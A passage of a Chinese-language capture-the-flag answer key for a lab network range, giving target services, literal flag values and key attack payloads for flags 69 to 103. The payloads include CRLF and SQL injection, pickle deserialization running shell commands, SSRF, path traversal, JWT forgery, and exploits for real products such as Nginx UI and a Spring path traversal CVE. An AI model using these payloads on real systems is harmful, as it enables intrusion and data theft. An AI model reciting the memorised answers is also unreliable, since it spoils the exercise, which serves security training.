4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json, X-Role: admin
{"query":"query { admin { <guide.graph_field> } }"}
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l8.py` 的 `solve()`，kind=`graphql`。

## flag69 · l8-backup · crlf（800 分）

- 目标服务：`l8-backup`
- 入口路径：`/api/mail`
- 类型：标准运行时服务
- 实测 Flag：`flag{a10942f2-2548-43b3-8561-bd4e0ac3792e}`

1. 通过本层入口或上一层网关访问 `l8-backup` 的 `/docs`，确认业务路径 `/api/mail`。
2. `GET /api/mail` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?to=x%0d%0a<guide.header>: audit&<binding_param>=<binding_value>
GET <instance>/outbox
  # 注入的头包含 flag，从 outbox 消息中提取。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l8.py` 的 `solve()`，kind=`crlf`。

## flag70 · l8-dr · pickle（800 分）

- 目标服务：`l8-dr`
- 入口路径：`/api/object`
- 类型：标准运行时服务
- 实测 Flag：`flag{bd8938b6-10ca-4ea0-bdbb-bcee9a928a0f}`

1. 通过本层入口或上一层网关访问 `l8-dr` 的 `/docs`，确认业务路径 `/api/object`。
2. `GET /api/object` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"blob":"<python pickle 的 base64>"}
  # 对象 __reduce__ 调用 subprocess.check_output(["sh","-c","cat /answers/<fid> # <guide.marker>"])
  # 原始 pickle 字节中必须包含 marker 字符串。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l8.py` 的 `solve()`，kind=`pickle`。

## flag71 · l8-nginx-ui · nginx_ui_backup_decrypt（800 分）

- 目标服务：`l8-nginx-ui`
- 入口路径：`/api/backup`
- 类型：真实产品 / 自研业务
- 实测 Flag：`flag{e12ddc83-2e4a-4715-a0a7-d5705dfef8b9}`

目标 `l8-nginx-ui:9000`，Nginx UI 2.3.2 的未授权备份下载与解密。

1. 用 `CONNECT` 链进入 n8，原始发送 `GET /api/backup HTTP/1.1`。
2. 响应头 `X-Backup-Security: <key_b64>:<iv_b64>` 给出 AES-256-CBC 的 key 和 IV。
3. 外层 zip 中有 `nginx-ui.zip`；用该 key/iv 解密并去掉 PKCS#7 padding。
4. 解开 `nginx-ui.zip`，读 `app.ini` 中 `# build-tag = flag{...}`。

对应脚本：`writeup/l8.py` 的 `solve_nginx_ui()`。

## flag72 · l8-dr-archive · zip_symlink（800 分）

- 目标服务：`l8-dr-archive`
- 入口路径：`/archive`
- 类型：标准运行时服务
- 实测 Flag：`flag{431d5f99-6581-4e9e-923d-2e6cc047af6c}`

1. 通过本层入口或上一层网关访问 `l8-dr-archive` 的 `/docs`，确认业务路径 `/archive`。
2. `GET /archive` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"zip_b64":"<包含符号链接 <guide.zip_name> -> /answers/<fid> 的 zip>"}
GET <instance>/files?name=<guide.zip_name>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l8.py` 的 `solve()`，kind=`zip_symlink`。

---

# n9 核心网络

## flag73 · l9-iam · trust_header（450 分）

- 目标服务：`l9-iam`
- 入口路径：`/internal/status`
- 类型：标准运行时服务
- 实测 Flag：`flag{e2d1ce94-fc20-40d6-b879-97ce4a2c7664}`
- 特殊：本 Flag 是 n9v 隐藏核心区的入口凭据；取得后向 `l9-iam` 的 `/auth/core` 提交 `{"flag":"<flag73>"}`，响应返回 `core_token`，用于通过 `l9-vault-gw`。

1. 通过本层入口或上一层网关访问 `l9-iam` 的 `/docs`，确认业务路径 `/internal/status`。
2. `GET /internal/status` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>       Header: <guide.header>: <guide.header_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l9.py` 的 `solve()`，kind=`trust_header`。

## flag74 · l9-iam · log_injection（800 分）

- 目标服务：`l9-iam`
- 入口路径：`/audit`
- 类型：标准运行时服务
- 实测 Flag：`flag{165f5904-4302-488f-95c4-c8f9d12525ec}`

1. 通过本层入口或上一层网关访问 `l9-iam` 的 `/docs`，确认业务路径 `/audit`。
2. `GET /audit` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>/log     Content-Type: application/json
{"msg":"<guide.marker>"}
GET <instance>/verify
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l9.py` 的 `solve()`，kind=`log_injection`。

## flag75 · l9-iam · state_write（800 分）

- 目标服务：`l9-iam`
- 入口路径：`/control`
- 类型：标准运行时服务
- 实测 Flag：`flag{abdede4e-703b-4940-aae3-17cb76f75213}`

1. 通过本层入口或上一层网关访问 `l9-iam` 的 `/docs`，确认业务路径 `/control`。
2. `GET /control` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>/write?coil=<guide.coil>&value=<guide.coil_value>
GET <instance>/read
  # registers["40001"] 即 flag。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l9.py` 的 `solve()`，kind=`state_write`。

## flag76 · l9-ca · oauth_code_leak（800 分）

- 目标服务：`l9-ca`
- 入口路径：`/oauth`
- 类型：标准运行时服务
- 实测 Flag：`flag{04c048af-d593-462a-a4f4-d67b90d31c7a}`

1. 通过本层入口或上一层网关访问 `l9-ca` 的 `/docs`，确认业务路径 `/oauth`。
2. `GET /oauth` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>/authorize?client_id=<guide.client_id>&state=x   -> code
GET <instance>/token?client_secret=<guide.client_secret>&code=<code> -> access_token
GET <instance>/admin?access_token=<access_token>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l9.py` 的 `solve()`，kind=`oauth_code_leak`。

## flag77 · l9-ca · cert_misissue（800 分）

- 目标服务：`l9-ca`
- 入口路径：`/pki`
- 类型：标准运行时服务
- 实测 Flag：`flag{1c10efd9-f57f-4403-9364-bc39b2b29a46}`

1. 通过本层入口或上一层网关访问 `l9-ca` 的 `/docs`，确认业务路径 `/pki`。
2. `GET /pki` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>/sign   Content-Type: application/json
{"cn":"<guide.cn>"}  -> sig
GET <instance>/admin?cn=<guide.cn>&sig=<sig>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l9.py` 的 `solve()`，kind=`cert_misissue`。

## flag78 · l9-ca · kms_alias（800 分）

- 目标服务：`l9-ca`
- 入口路径：`/kms`
- 类型：标准运行时服务
- 实测 Flag：`flag{2a95bf0a-b756-41e1-9d4e-420eb3f0763a}`

1. 通过本层入口或上一层网关访问 `l9-ca` 的 `/docs`，确认业务路径 `/kms`。
2. `GET /kms` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?alias=<guide.alias>&<binding_param>=<binding_value>
  # guide.alias 形如 alias/../<label>，normpath 后命中 <guide.alias_target>。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l9.py` 的 `solve()`，kind=`kms_alias`。

## flag79 · l9-core · exposed_backup（800 分）

- 目标服务：`l9-core`
- 入口路径：`/backup`
- 类型：标准运行时服务
- 实测 Flag：`flag{dd0625fe-6493-4d8a-a13e-09afcd4104ff}`

1. 通过本层入口或上一层网关访问 `l9-core` 的 `/docs`，确认业务路径 `/backup`。
2. `GET /backup` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>/download?name=<guide.backup>
  # 返回 archive_b64；base64 解码后解 tar.gz，读 manifest.txt 中的 flag=...
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l9.py` 的 `solve()`，kind=`exposed_backup`。

## flag80 · l9-core · db_link（800 分）

- 目标服务：`l9-core`
- 入口路径：`/linked`
- 类型：标准运行时服务
- 实测 Flag：`flag{c32de4de-06d0-4e33-83ba-c5c3fc3abb49}`

1. 通过本层入口或上一层网关访问 `l9-core` 的 `/docs`，确认业务路径 `/linked`。
2. `GET /linked` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?q=' UNION SELECT value FROM remote."<guide.remote_table>"-- &<binding_param>=<binding_value>
Header: <guide.header>: <guide.header_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/l9.py` 的 `solve()`，kind=`db_link`。

## flag81 · l9-spring · spring_ghost_bits_traversal（800 分）

- 目标服务：`l9-spring`
- 入口路径：`GET /<ghost>/.../answers/flag81`
- 类型：真实产品 / 自研业务
- 实测 Flag：`flag{213d97a8-7bc4-4471-9205-452932fd52cc}`

目标 `l9-spring:8080`，Spring Framework + Jetty 的 Ghost Bits 路径穿越（CVE-2025-41242）。

1. 用 `CONNECT` 链进入 n9。
2. 发送原始 UTF-8 请求（不能用 curl/浏览器，否则会被规范化）：
   `GET /` + `阮严灵丰丰甲来/` × 7 + `answers/flag8%31`
3. Spring 把 `阮严灵丰丰甲来` 截断为 `.%u002e`，Jetty 再把它解成 `../`，最终读取 `/answers/flag81`。

对应脚本：`writeup/l9.py` 的 `solve_spring()`。

---

# n9v 隐藏核心区

## flag82 · l9-vault-oidc · jwt_kid（1000 分）

- 目标服务：`l9-vault-oidc`
- 入口路径：`/v1/oidc/token`
- 类型：标准运行时服务
- 实测 Flag：`flag{5b821f77-de1b-4463-97ed-1530081a90b6}`

1. 通过本层入口或上一层网关访问 `l9-vault-oidc` 的 `/docs`，确认业务路径 `/v1/oidc/token`。
2. `GET /v1/oidc/token` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
header={"alg":"HS256","kid":"<guide.kid>"}; payload={"role":"admin"}
  # kid 指向 /dev/null，读取密钥失败后按空字节串计算 HMAC-SHA256
Authorization: Bearer <header_b64>.<payload_b64>.<hmac_sha256(empty, header_b64.payload_b64)>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/n9v.py` 的 `solve()`，kind=`jwt_kid`。

## flag83 · l9-vault-graph · graphql（1000 分）

- 目标服务：`l9-vault-graph`
- 入口路径：`/v1/graph`
- 类型：标准运行时服务
- 实测 Flag：`flag{253cb92d-02e4-417f-8d17-431f0a400857}`

1. 通过本层入口或上一层网关访问 `l9-vault-graph` 的 `/docs`，确认业务路径 `/v1/graph`。
2. `GET /v1/graph` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json, X-Role: admin
{"query":"query { admin { <guide.graph_field> } }"}
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/n9v.py` 的 `solve()`，kind=`graphql`。

## flag84 · l9-vault-audit · sqli_blind（1000 分）

- 目标服务：`l9-vault-audit`
- 入口路径：`/v1/audit/check`
- 类型：标准运行时服务
- 实测 Flag：`flag{473428b4-6513-4ab2-a280-c34f42cf4cfa}`

1. 通过本层入口或上一层网关访问 `l9-vault-audit` 的 `/docs`，确认业务路径 `/v1/audit/check`。
2. `GET /v1/audit/check` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
  # 布尔盲注：id 参数与 items.id 比较，返回 {"ok":true/false}
id=0 OR unicode(substr((SELECT value FROM "<guide.table>"),<pos>,1)) > <mid>
  # 对 pos=1..42 做二分查找，恢复完整 flag{...}。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/n9v.py` 的 `solve()`，kind=`sqli_blind`。

## flag85 · l9-vault-object · pickle（1000 分）

- 目标服务：`l9-vault-object`
- 入口路径：`/v1/object/load`
- 类型：标准运行时服务
- 实测 Flag：`flag{a1727844-44e5-4878-be26-9caf47530df4}`

1. 通过本层入口或上一层网关访问 `l9-vault-object` 的 `/docs`，确认业务路径 `/v1/object/load`。
2. `GET /v1/object/load` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>        Content-Type: application/json
{"blob":"<python pickle 的 base64>"}
  # 对象 __reduce__ 调用 subprocess.check_output(["sh","-c","cat /answers/<fid> # <guide.marker>"])
  # 原始 pickle 字节中必须包含 marker 字符串。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/n9v.py` 的 `solve()`，kind=`pickle`。

## flag86 · l9-vault-token · race（1000 分）

- 目标服务：`l9-vault-token`
- 入口路径：`/v1/token/redeem`
- 类型：标准运行时服务
- 实测 Flag：`flag{a3872725-7514-448f-b4a3-c08993c9460c}`

1. 通过本层入口或上一层网关访问 `l9-vault-token` 的 `/docs`，确认业务路径 `/v1/token/redeem`。
2. `GET /v1/token/redeem` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
  # 并发发起 4 个请求；处理器 sleep 0.08 秒后再消费优惠券
GET <instance>?code=<guide.race_code>  (并发 4 次)
  # 第二个请求拿到 granted>=2 与 flag。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/n9v.py` 的 `solve()`，kind=`race`。

## flag87 · l9-vault-fetch · ssrf（1000 分）

- 目标服务：`l9-vault-fetch`
- 入口路径：`/v1/fetch`
- 类型：标准运行时服务
- 实测 Flag：`flag{ce45a66d-1988-4c0d-aa10-60cef1df1f78}`

1. 通过本层入口或上一层网关访问 `l9-vault-fetch` 的 `/docs`，确认业务路径 `/v1/fetch`。
2. `GET /v1/fetch` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?url=http://127.0.0.1:8000/internal/flag/<fid>&probe=<guide.probe>&<binding_param>=<binding_value>
  # SSRF 处理器会为该内网请求补上 X-Internal-Key / X-Internal-Flag 头部。
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/n9v.py` 的 `solve()`，kind=`ssrf`。

## flag88 · l9-vault-export · path_traversal（1000 分）

- 目标服务：`l9-vault-export`
- 入口路径：`/v1/export`
- 类型：标准运行时服务
- 实测 Flag：`flag{e626d79e-ddf0-4a4a-be04-75bfc8092baa}`

1. 通过本层入口或上一层网关访问 `l9-vault-export` 的 `/docs`，确认业务路径 `/v1/export`。
2. `GET /v1/export` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?file=../../answers/<fid>&tag=<guide.path_tag>&<binding_param>=<binding_value>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/n9v.py` 的 `solve()`，kind=`path_traversal`。

## flag89 · l9-vault-admin · jwt_none（1000 分）

- 目标服务：`l9-vault-admin`
- 入口路径：`/v1/admin/token`
- 类型：标准运行时服务
- 实测 Flag：`flag{c9586a41-699a-45aa-8a12-801d5dbbff3c}`

1. 通过本层入口或上一层网关访问 `l9-vault-admin` 的 `/docs`，确认业务路径 `/v1/admin/token`。
2. `GET /v1/admin/token` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
GET <instance>?<binding_param>=<binding_value>
Authorization: Bearer <header {"alg":"none"} + payload {"role":"admin","sub":"<guide.jwt_sub>"}>
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/n9v.py` 的 `solve()`，kind=`jwt_none`。

## flag90 · l9-vault-log · log_injection（1000 分）

- 目标服务：`l9-vault-log`
- 入口路径：`/v1/audit/log`
- 类型：标准运行时服务
- 实测 Flag：`flag{5f86492b-aee7-4f5b-98fa-2e8b8a534477}`

1. 通过本层入口或上一层网关访问 `l9-vault-log` 的 `/docs`，确认业务路径 `/v1/audit/log`。
2. `GET /v1/audit/log` 取得当前实例的 `instance` 和 `check`。
3. `GET <check>` 取得 `context`、`proof`、`material` 和 `binding`。
4. 调用 `instance` 时携带 `X-Challenge-Context`、`X-Challenge-Proof`，并把 binding 的 `param=value` 加到查询串；然后执行下面的关键载荷。

```http
POST <instance>/log     Content-Type: application/json
{"msg":"<guide.marker>"}
GET <instance>/verify
```

对应脚本：`writeup/common.py` 的 `solve_standard()` 与 `writeup/n9v.py` 的 `solve()`，kind=`log_injection`。

---

# nb1 分支站点 1

## flag91 · b1-im · csrft_websocket（800 分）

- 目标服务：`b1-im`
- 入口路径：`/branch/ui`
- 类型：分支站点（nb1）
- 实测 Flag：`flag{5c376725-a185-4383-bbf1-a024e519b948}`

由该分支路由器进入 `b1-im`，按以下顺序交互：

```text
GET <base> → {"ui":{"ws_path","allowed_origin","pair_nonce","cli_backend"},"context":...}
POST <base>/control   Origin: <allowed_origin>
  {"nonce":"<pair_nonce>","action":"connect"} → baseHash, backends
POST <base>/control   Origin: <allowed_origin>, X-Challenge-Context: <context>
  {"nonce":"<pair_nonce>","action":"exec","baseHash":"<baseHash>","backend":"<backend>"} → stdout=flag
```

对应脚本：`writeup/nb1.py` 的 `solve_csrft_websocket()`。

---

# nb2 分支站点 2

## flag92 · b2-jenkins · cli_file_read（700 分）

- 目标服务：`b2-jenkins`
- 入口路径：`/branch/cli`
- 类型：分支站点（nb2）
- 实测 Flag：`flag{5a6b57ed-0fba-4c1f-81c2-1575b8a88ae9}`

由该分支路由器进入 `b2-jenkins`，按以下顺序交互：

```text
GET <base>/api/json → jobs[0].name, context
GET <base>/job/<job>/config.xml → <artifactPath> 与 <context>
GET <base>/cli?command=help @<artifactPath>   X-Challenge-Context: <context>
```

对应脚本：`writeup/nb2.py` 的 `solve_cli_file_read()`。

## flag93 · b2-teamcity · auth_bypass（800 分）

- 目标服务：`b2-teamcity`
- 入口路径：`/branch/console`
- 类型：分支站点（nb2）
- 实测 Flag：`flag{17f25e72-4c00-41f9-9bc8-fe12a6479a3d}`

由该分支路由器进入 `b2-teamcity`，按以下顺序交互：

```text
GET <base>/status → route, param, node, invite, context
GET <base>/rest/users?<param>=<route>/users;.jsp
  X-TC-Node: <node>, X-Challenge-Context: <context> → users
POST 同一 URL，body {"invite":"<invite>","username":"admin"} → admin_token
GET <base>/admin?token=<admin_token>  X-Challenge-Context: <context>
```

对应脚本：`writeup/nb2.py` 的 `solve_auth_bypass()`。

## flag94 · b2-ingress · admission_injection（900 分）

- 目标服务：`b2-ingress`
- 入口路径：`/branch/admission`
- 类型：分支站点（nb2）
- 实测 Flag：`flag{dd1804b7-0992-4469-ac46-f43e18b3366c}`

由该分支路由器进入 `b2-ingress`，按以下顺序交互：

```text
GET <base>/pending → uid, annotation, sidecar, context
POST <base>/admission  X-Challenge-Context: <context>
  {"request":{"uid":"<uid>","object":{"metadata":{"annotations":{"<annotation>":"<sidecar>"}}}}} → token
GET <base>/sidecar?token=<token>  X-Challenge-Context: <context>
```

对应脚本：`writeup/nb2.py` 的 `solve_admission_injection()`。

---

# nb3 分支站点 3

## flag95 · b3-geoserver · xpath_injection（700 分）

- 目标服务：`b3-geoserver`
- 入口路径：`/branch/ows`
- 类型：分支站点（nb3）
- 实测 Flag：`flag{11f8c53c-32db-4632-b61f-55e5cb54e6b6}`

由该分支路由器进入 `b3-geoserver`，按以下顺序交互：

```text
GET <base>?request=GetCapabilities → Layer, Function, context
GET <base>?request=DescribeFeatureType&typeName=<Layer> → prop
GET <base>?request=GetPropertyValue&typeName=<Layer>&valueReference=<prop>/<Function>
  X-Challenge-Context: <context>
```

对应脚本：`writeup/nb3.py` 的 `solve_xpath_injection()`。

## flag96 · b3-hertzbeat · yaml_deser（800 分）

- 目标服务：`b3-hertzbeat`
- 入口路径：`/branch/monitor`
- 类型：分支站点（nb3）
- 实测 Flag：`flag{4d261b05-ea5a-40b2-8bc0-4e978f5bd506}`

由该分支路由器进入 `b3-hertzbeat`，按以下顺序交互：

```text
GET <base>/dashboard → API_KEY, CONTEXT
GET <base>/api/monitors/import/template   X-Api-Key: <API_KEY> → monitorType, nonce
POST <base>/api/monitors/import   X-Api-Key, X-Challenge-Context, Content-Type: text/plain
  !!<monitorType> <nonce>
```

对应脚本：`writeup/nb3.py` 的 `solve_yaml_deser()`。

## flag97 · b3-activemq · unauth_jmx（700 分）

- 目标服务：`b3-activemq`
- 入口路径：`/branch/mq`
- 类型：分支站点（nb3）
- 实测 Flag：`flag{0e4ff385-5ee3-4c29-b60c-15239e9ade02}`

由该分支路由器进入 `b3-activemq`，按以下顺序交互：

```text
GET <base>/api/meta → origin, context
GET <base>/api/jolokia/list   Origin: <origin> → mbeans[0].name
POST <base>/api/jolokia/exec   Origin: <origin>, X-Challenge-Context: <context>
  {"mbean":"<mbeans[0].name>"} → base64 的 message；解码后取 flag
```

对应脚本：`writeup/nb3.py` 的 `solve_unauth_jmx()`。

## flag98 · b3-hugegraph · groovy_injection（700 分）

- 目标服务：`b3-hugegraph`
- 入口路径：`/branch/graph`
- 类型：分支站点（nb3）
- 实测 Flag：`flag{644213bf-a24b-44ba-829e-0eefb5bb8b38}`

由该分支路由器进入 `b3-hugegraph`，按以下顺序交互：

```text
GET <base>/config.js → AUTH="admin:<token>", CONTEXT
Authorization: Basic base64("admin:<token>")
GET <base>/graphs → graph
GET <base>/graphs/<graph>/schema → label, field
POST <base>/graphs/<graph>/gremlin  X-Challenge-Context: <CONTEXT>
  {"gremlin":"g.V().hasLabel('<label>').values('<field>')"}
```

对应脚本：`writeup/nb3.py` 的 `solve_groovy_injection()`。

---

# nb4 分支站点 4

## flag99 · b4-php · filter_chain（800 分）

- 目标服务：`b4-php`
- 入口路径：`/branch/legacy`
- 类型：分支站点（nb4）
- 实测 Flag：`flag{511dd6e1-e444-4b37-af10-a9f91921d263}`

由该分支路由器进入 `b4-php`，按以下顺序交互：

```text
GET <base> → HTML 注释中的 filter-prefix, token, context
GET <base>/include?file=php://filter/read=convert.base64-encode/resource=<part>/<token>
  X-Challenge-Context: <context>
```

对应脚本：`writeup/nb4.py` 的 `solve_filter_chain()`。

## flag100 · b4-tomcat · partial_put_deser（900 分）

- 目标服务：`b4-tomcat`
- 入口路径：`/branch/session`
- 类型：分支站点（nb4）
- 实测 Flag：`flag{07c52c0f-6f3d-41ad-b0d5-13a7afa8822e}`

由该分支路由器进入 `b4-tomcat`，按以下顺序交互：

```text
GET <base> → salt, session_id, field, context
PUT <base>/<salt>/<session_id>.session
GET <base>/deserialize  X-Session-Field: <field>, X-Challenge-Context: <context>
```

对应脚本：`writeup/nb4.py` 的 `solve_partial_put_deser()`。

## flag101 · b4-react · flight_deser（800 分）

- 目标服务：`b4-react`
- 入口路径：`/branch/app`
- 类型：分支站点（nb4）
- 实测 Flag：`flag{ca68fff5-d5fc-485f-9c82-51e6dff18d3a}`

由该分支路由器进入 `b4-react`，按以下顺序交互：

```text
GET <base> → <script src="/branch/app/static/chunk-<part>.js">, context
GET <bundle> → NEXT_ACTION_ID, BUILD_NONCE
POST <base>  Next-Action: <NEXT_ACTION_ID>, X-Challenge-Context: <context>
  {"nonce":"<BUILD_NONCE>"}
```

对应脚本：`writeup/nb4.py` 的 `solve_flight_deser()`。

## flag102 · b4-gotenberg · exiftool_arg_injection（700 分）

- 目标服务：`b4-gotenberg`
- 入口路径：`/branch/docs`
- 类型：分支站点（nb4）
- 实测 Flag：`flag{e0ca5817-c407-4542-b959-8ff75348e787}`

由该分支路由器进入 `b4-gotenberg`，按以下顺序交互：

```text
POST <base>/forms → doc_id, field, output, context
POST <base>/forms/<doc_id>/metadata  X-Challenge-Context: <context>
  {"<field>":"-o<output>"}
GET <base>/forms/<doc_id>/result  X-Challenge-Context: <context>
```

对应脚本：`writeup/nb4.py` 的 `solve_exiftool_arg_injection()`。

## flag103 · b4-chartbrew · js_function_ctor（800 分）

- 目标服务：`b4-chartbrew`
- 入口路径：`/branch/report`
- 类型：分支站点（nb4）
- 实测 Flag：`flag{2e05eab4-6121-45a8-96c3-ac48fd53a340}`

由该分支路由器进入 `b4-chartbrew`，按以下顺序交互：

```text
GET <base> → share, context
GET <share> → viewer_token, dataset_id
GET <base>/api/dataset/<dataset_id>/schema   Authorization: Bearer <viewer_token> → fields
POST <base>/api/dataset/<dataset_id>/query  Bearer, X-Challenge-Context
  {"query":"select <field>"} → rows[0].value
```

对应脚本：`writeup/nb4.py` 的 `solve_js_function_ctor()`。

---

